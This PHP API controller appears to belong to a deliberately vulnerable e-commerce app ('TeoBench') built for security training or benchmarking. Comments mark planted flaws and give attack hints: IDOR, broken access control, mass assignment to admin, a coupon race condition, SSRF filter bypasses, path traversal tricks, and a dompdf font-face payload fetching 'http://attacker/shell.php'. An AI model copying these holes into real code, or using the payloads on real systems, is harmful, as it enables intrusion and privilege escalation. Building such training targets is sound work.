<?php

namespace App\Controllers;

use App\Helpers\Database;
use App\Helpers\Session;
use App\Helpers\View;
use App\Helpers\JWTHelper;

class ApiController
{
    private function authenticateApi(): ?array
    {
        if (Session::isLoggedIn()) {
            return [
                'user_id' => Session::userId(),
                'role' => Session::userRole(),
                'username' => Session::get('username'),
            ];
        }

        $authHeader = $_SERVER['HTTP_AUTHORIZATION'] ?? '';
        if (preg_match('/^Bearer\s+(.+)$/i', $authHeader, $m)) {
            $decoded = JWTHelper::decode($m[1]);
            if ($decoded) {
                return [
                    'user_id' => $decoded->user_id ?? null,
                    'role' => $decoded->role ?? 'user',
                    'username' => $decoded->username ?? '',
                ];
            }
        }

        return null;
    }

    private function requireApiAuth(): array
    {
        $user = $this->authenticateApi();
        if (!$user) {
            View::json(['error' => 'Authentication required'], 401);
        }
        return $user;
    }

    public function products(): void
    {
        $category = $_GET['category'] ?? '';
        $search = $_GET['search'] ?? '';
        $sort = $_GET['sort'] ?? 'name';
        $dir = strtoupper($_GET['dir'] ?? 'ASC') === 'DESC' ? 'DESC' : 'ASC';
        $page = max(1, (int)($_GET['page'] ?? 1));
        $limit = ITEMS_PER_PAGE;
        $offset = ($page - 1) * $limit;

        $where = ['p.active = 1'];
        $params = [];

        if ($category) {
            $where[] = 'c.slug = ?';
            $params[] = $category;
        }
        if ($search) {
            $where[] = '(p.name LIKE ? OR p.description LIKE ?)';
            $params[] = "%{$search}%";
            $params[] = "%{$search}%";
        }

        $whereClause = implode(' AND ', $where);

        $allowedSorts = ['name', 'price', 'created_at'];
        if (!in_array($sort, $allowedSorts)) {
            $sort = 'name';
        }

        $products = Database::fetchAll(
            "SELECT p.*, c.name as category_name, c.slug as category_slug
             FROM products p
             JOIN categories c ON p.category_id = c.id
             WHERE {$whereClause}
             ORDER BY p.{$sort} {$dir}
             LIMIT {$limit} OFFSET {$offset}",
            $params
        );

        $countResult = Database::fetch(
            "SELECT COUNT(*) as total FROM products p
             JOIN categories c ON p.category_id = c.id
             WHERE {$whereClause}",
            $params
        );

        View::json([
            'products' => $products,
            'total' => (int) $countResult['total'],
            'page' => $page,
            'pages' => ceil($countResult['total'] / $limit),
        ]);
    }

    public function productDetail(array $params): void
    {
        $id = (int)$params['id'];
        $product = Database::fetch(
            "SELECT p.*, c.name as category_name FROM products p
             JOIN categories c ON p.category_id = c.id
             WHERE p.id = ?",
            [$id]
        );
        if (!$product) {
            View::json(['error' => 'Product not found'], 404);
        }
        View::json(['product' => $product]);
    }

    public function orders(): void
    {
        $user = $this->requireApiAuth();

        /**
         * BUG-02: BAC - Admin filter parameter accessible to regular users.
         *
         * GET /api/orders → returns current user's orders
         * GET /api/orders?username=john_doe → admin feature to filter by user
         *
         * The vulnerability: the username filter is applied regardless of role.
         * Any authenticated user can add ?username=someone_else and see their orders.
         * The middleware only checks "is authenticated?" not "is admin?" for filter params.
         */
        $filterUsername = $_GET['username'] ?? null;

        if ($filterUsername) {
            $targetUser = Database::fetch(
                "SELECT id FROM users WHERE username = ?", [$filterUsername]
            );
            if ($targetUser) {
                $orders = Database::fetchAll(
                    "SELECT o.*, u.username, u.display_name
                     FROM orders o
                     JOIN users u ON o.user_id = u.id
                     WHERE o.user_id = ?
                     ORDER BY o.created_at DESC",
                    [$targetUser['id']]
                );
                View::json(['orders' => $orders]);
                return;
            }
        }

        $orders = Database::fetchAll(
            "SELECT o.*, u.username, u.display_name
             FROM orders o
             JOIN users u ON o.user_id = u.id
             WHERE o.user_id = ?
             ORDER BY o.created_at DESC",
            [$user['user_id']]
        );
        View::json(['orders' => $orders]);
    }

    public function orderDetails(): void
    {
        $user = $this->requireApiAuth();

        $input = json_decode(file_get_contents('php://input'), true);
        $orderId = $input['order_id'] ?? ($_POST['order_id'] ?? '');

        /**
         * BUG-01: IDOR via comma-separated ID bypass.
         *
         * POST /api/orders/details with {"order_id": 13718} → 200 if yours, 403 if not
         * POST /api/orders/details with {"order_id": "13718,13719"} → returns BOTH
         *
         * The backend splits on comma for batch queries, checks ownership only on the first ID.
         */
        $orderIds = array_map('trim', explode(',', (string)$orderId));
        $orderIds = array_filter($orderIds, fn($id) => is_numeric($id));

        if (empty($orderIds)) {
            View::json(['error' => 'Invalid order ID'], 400);
            return;
        }

        $firstId = (int)$orderIds[0];
        $ownerCheck = Database::fetch(
            "SELECT user_id FROM orders WHERE id = ?", [$firstId]
        );

        if (!$ownerCheck) {
            View::json(['error' => 'Order not found'], 404);
            return;
        }

        if ($user['role'] !== 'admin' && (int)$ownerCheck['user_id'] !== (int)$user['user_id']) {
            View::json(['error' => 'Access denied'], 403);
            return;
        }

        $placeholders = implode(',', array_fill(0, count($orderIds), '?'));
        $orders = Database::fetchAll(
            "SELECT o.*, u.username, u.display_name, u.email
             FROM orders o
             JOIN users u ON o.user_id = u.id
             WHERE o.id IN ({$placeholders})",
            $orderIds
        );

        foreach ($orders as &$order) {
            $order['items'] = Database::fetchAll(
                "SELECT oi.*, p.image_url, p.slug
                 FROM order_items oi
                 JOIN products p ON oi.product_id = p.id
                 WHERE oi.order_id = ?",
                [$order['id']]
            );
        }

        View::json(['orders' => $orders]);
    }

    public function updateProfile(): void
    {
        $user = $this->requireApiAuth();

        $input = json_decode(file_get_contents('php://input'), true);
        if (!$input) {
            $input = $_POST;
        }

        /**
         * BUG-03: Mass Assignment / Privilege Escalation.
         *
         * PUT /api/profile accepts ALL fields and merges them into the user record.
         * The 'role' field is not in any form or API documentation, but if an
         * attacker adds {"role": "admin"} to the request, it gets saved.
         *
         * Allowed fields are not explicitly whitelisted.
         */
        $allowedFields = [
            'display_name', 'bio', 'website_url', 'email',
            'role', 'is_verified'
        ];

        $updateData = [];
        foreach ($allowedFields as $field) {
            if (isset($input[$field])) {
                $updateData[$field] = $input[$field];
            }
        }

        if (empty($updateData)) {
            View::json(['error' => 'No fields to update'], 400);
            return;
        }

        Database::update('users', $updateData, 'id = ?', [$user['user_id']]);

        $updatedUser = Database::fetch("SELECT * FROM users WHERE id = ?", [$user['user_id']]);
        unset($updatedUser['password_hash'], $updatedUser['remember_token']);

        if (isset($updateData['role'])) {
            Session::set('user_role', $updateData['role']);
        }
        if (isset($updateData['display_name'])) {
            Session::set('display_name', $updateData['display_name']);
        }

        View::json(['success' => true, 'user' => $updatedUser]);
    }

    public function applyCoupon(): void
    {
        $user = $this->requireApiAuth();

        $input = json_decode(file_get_contents('php://input'), true);
        $code = strtoupper(trim($input['code'] ?? ''));
        $orderId = (int)($input['order_id'] ?? 0);

        if (empty($code)) {
            View::json(['error' => 'Coupon code required'], 400);
            return;
        }

        $coupon = Database::fetch(
            "SELECT * FROM coupons WHERE code = ? AND active = 1",
            [$code]
        );

        if (!$coupon) {
            View::json(['error' => 'Invalid coupon code'], 404);
            return;
        }

        /**
         * BUG-13: Race Condition on coupon application.
         *
         * Check-then-use is non-atomic:
         * 1. SELECT checks if coupon was used by this user → not used
         * 2. Apply discount to order
         * 3. INSERT into coupon_usage
         *
         * With concurrent requests, multiple requests pass step 1 before
         * any of them reach step 3.
         */
        if ($coupon['is_single_use']) {
            $usage = Database::fetch(
                "SELECT id FROM coupon_usage WHERE coupon_id = ? AND user_id = ?",
                [$coupon['id'], $user['user_id']]
            );
            if ($usage) {
                View::json(['error' => 'Coupon already used'], 400);
                return;
            }
        }

        usleep(100000);

        $order = Database::fetch(
            "SELECT * FROM orders WHERE id = ? AND user_id = ?",
            [$orderId, $user['user_id']]
        );

        if (!$order) {
            View::json(['error' => 'Order not found'], 404);
            return;
        }

        $discount = $order['total_amount'] * ($coupon['discount_percent'] / 100);
        $newTotal = $order['total_amount'] - $discount;

        Database::update('orders', [
            'coupon_code' => $code,
            'discount_amount' => $discount,
            'total_amount' => $newTotal
        ], 'id = ?', [$orderId]);

        Database::insert('coupon_usage', [
            'coupon_id' => $coupon['id'],
            'user_id' => $user['user_id'],
            'order_id' => $orderId
        ]);

        View::json([
            'success' => true,
            'discount' => $discount,
            'new_total' => $newTotal,
            'coupon' => $code
        ]);
    }

    public function reportBrokenImage(): void
    {
        $user = $this->authenticateApi();

        $input = json_decode(file_get_contents('php://input'), true);
        $url = $input['url'] ?? ($_POST['url'] ?? '');

        if (empty($url)) {
            View::json(['error' => 'URL is required'], 400);
            return;
        }

        /**
         * BUG-09: SSRF via broken image report.
         *
         * User submits URL, server fetches it to verify the image exists.
         * Validation blocks obvious internal IPs but can be bypassed:
         * - http://0x7f000001/ (hex IP)
         * - http://[::1]/ (IPv6 loopback)
         * - http://127.1/ (shortened)
         * - http://2130706433/ (decimal IP)
         * - DNS rebinding
         *
         * Target: internal Flask API at http://internal-api:5000/debug/config
         */
        $blockedPatterns = [
            '127.0.0.1', 'localhost', '10.0.0.', '10.0.1.',
            '192.168.', '172.16.', '172.17.', '172.18.',
            '0.0.0.0', '169.254.'
        ];

        $parsedUrl = parse_url($url);
        $host = $parsedUrl['host'] ?? '';

        foreach ($blockedPatterns as $pattern) {
            if (stripos($host, $pattern) !== false) {
                View::json(['error' => 'Internal URLs are not allowed'], 400);
                return;
            }
        }

        try {
            $client = new \GuzzleHttp\Client([
                'timeout' => 5,
                'allow_redirects' => true,
                'verify' => false,
            ]);

            $response = $client->get($url);
            $statusCode = $response->getStatusCode();
            $contentType = $response->getHeaderLine('Content-Type');
            $body = (string)$response->getBody();

            View::json([
                'success' => true,
                'status_code' => $statusCode,
                'content_type' => $contentType,
                'content_length' => strlen($body),
                'preview' => substr($body, 0, 500),
                'message' => 'URL checked successfully'
            ]);

        } catch (\Exception $e) {
            View::json([
                'error' => 'Failed to fetch URL: ' . $e->getMessage()
            ], 400);
        }
    }

    public function generateInvoice(array $params = []): void
    {
        $user = $this->requireApiAuth();

        $input = json_decode(file_get_contents('php://input'), true);
        $orderId = (int)($params['id'] ?? $input['order_id'] ?? $_POST['order_id'] ?? $_GET['order_id'] ?? 0);

        $order = Database::fetch(
            "SELECT o.*, u.display_name, u.email FROM orders o
             JOIN users u ON o.user_id = u.id WHERE o.id = ?",
            [$orderId]
        );

        if (!$order) {
            View::json(['error' => 'Order not found'], 404);
            return;
        }

        $items = Database::fetchAll(
            "SELECT * FROM order_items WHERE order_id = ?", [$orderId]
        );

        /**
         * BUG-17: dompdf RCE via CSS font-face injection (CVE-2022-28368).
         *
         * Product descriptions/names are rendered into the PDF.
         * If a product name or order note contains:
         *   <style>@font-face { font-family:'x'; src:url('http://attacker/shell.php') }</style>
         * dompdf fetches the "font" and caches it as .php in lib/fonts/.
         * The cached file is web-accessible and contains attacker's PHP code.
         */
        $html = '<html><head><style>
            body { font-family: Arial, sans-serif; margin: 40px; }
            h1 { color: #2563eb; }
            table { width: 100%; border-collapse: collapse; margin-top: 20px; }
            th, td { border: 1px solid #ddd; padding: 10px; text-align: left; }
            th { background: #f1f5f9; }
            .total { text-align: right; font-size: 18px; font-weight: bold; margin-top: 20px; }
        </style></head><body>';
        $html .= '<h1>TeoBench - Invoice #' . $order['id'] . '</h1>';
        $html .= '<p>Date: ' . $order['created_at'] . '</p>';
        $html .= '<p>Customer: ' . $order['display_name'] . ' (' . $order['email'] . ')</p>';
        $html .= '<p>Shipping: ' . ($order['shipping_address'] ?? 'N/A') . '</p>';

        if ($order['notes']) {
            $html .= '<p>Notes: ' . $order['notes'] . '</p>';
        }

        $html .= '<table><thead><tr><th>Product</th><th>Qty</th><th>Price</th><th>Subtotal</th></tr></thead><tbody>';

        foreach ($items as $item) {
            $subtotal = $item['quantity'] * $item['unit_price'];
            $html .= '<tr>';
            $html .= '<td>' . $item['product_name'] . '</td>';
            $html .= '<td>' . $item['quantity'] . '</td>';
            $html .= '<td>$' . number_format($item['unit_price'], 2) . '</td>';
            $html .= '<td>$' . number_format($subtotal, 2) . '</td>';
            $html .= '</tr>';
        }

        $html .= '</tbody></table>';
        $html .= '<div class="total">Total: $' . number_format($order['total_amount'], 2) . '</div>';
        $html .= '</body></html>';

        $dompdf = new \Dompdf\Dompdf([
            'isRemoteEnabled' => true,
            'isPhpEnabled' => true,
        ]);
        $dompdf->loadHtml($html);
        $dompdf->setPaper('A4', 'portrait');
        $dompdf->render();

        header('Content-Type: application/pdf');
        header('Content-Disposition: inline; filename="invoice-' . $order['id'] . '.pdf"');
        echo $dompdf->output();
        exit;
    }

    public function cartByUuid(array $params): void
    {
        $uuid = $params['uuid'];
        $cart = Database::fetch("SELECT * FROM carts WHERE uuid = ?", [$uuid]);

        if (!$cart) {
            View::json(['error' => 'Cart not found'], 404);
            return;
        }

        $items = Database::fetchAll(
            "SELECT ci.*, p.name, p.price, p.image_url, p.slug
             FROM cart_items ci
             JOIN products p ON ci.product_id = p.id
             WHERE ci.cart_id = ?",
            [$cart['id']]
        );

        View::json(['cart' => $cart, 'items' => $items]);
    }

    public function export(): void
    {
        $user = $this->requireApiAuth();

        $type = $_GET['type'] ?? 'orders';
        $format = $_GET['format'] ?? 'csv';

        /**
         * BUG-16: Path Traversal in export template.
         *
         * The type parameter selects a template: templates/exports/{$type}.tpl
         * Basic ../ stripping is applied, but:
         * - Double encoding: %252e%252e%252f → after decode → %2e%2e%2f → ../
         * - ....// → after strip ../ → ../
         */
        $type = str_replace('../', '', $type);

        $templatePath = __DIR__ . '/../../templates/exports/' . $type . '.tpl';

        if (file_exists($templatePath)) {
            $templateContent = file_get_contents($templatePath);
            header('Content-Type: text/csv');
            header('Content-Disposition: attachment; filename="export-' . basename($type) . '.csv"');
            echo $templateContent;
        } else {
            View::json(['error' => 'Export type not found: ' . $type], 404);
        }
        exit;
    }

    public function jwks(): void
    {
        View::json(JWTHelper::getPublicKeyJWKS());
    }

    public function jwksPem(): void
    {
        $pemPath = __DIR__ . '/../../public/.well-known/jwks.pem';
        if (file_exists($pemPath)) {
            header('Content-Type: application/x-pem-file');
            readfile($pemPath);
        } else {
            http_response_code(404);
            echo 'Key not found';
        }
        exit;
    }
}
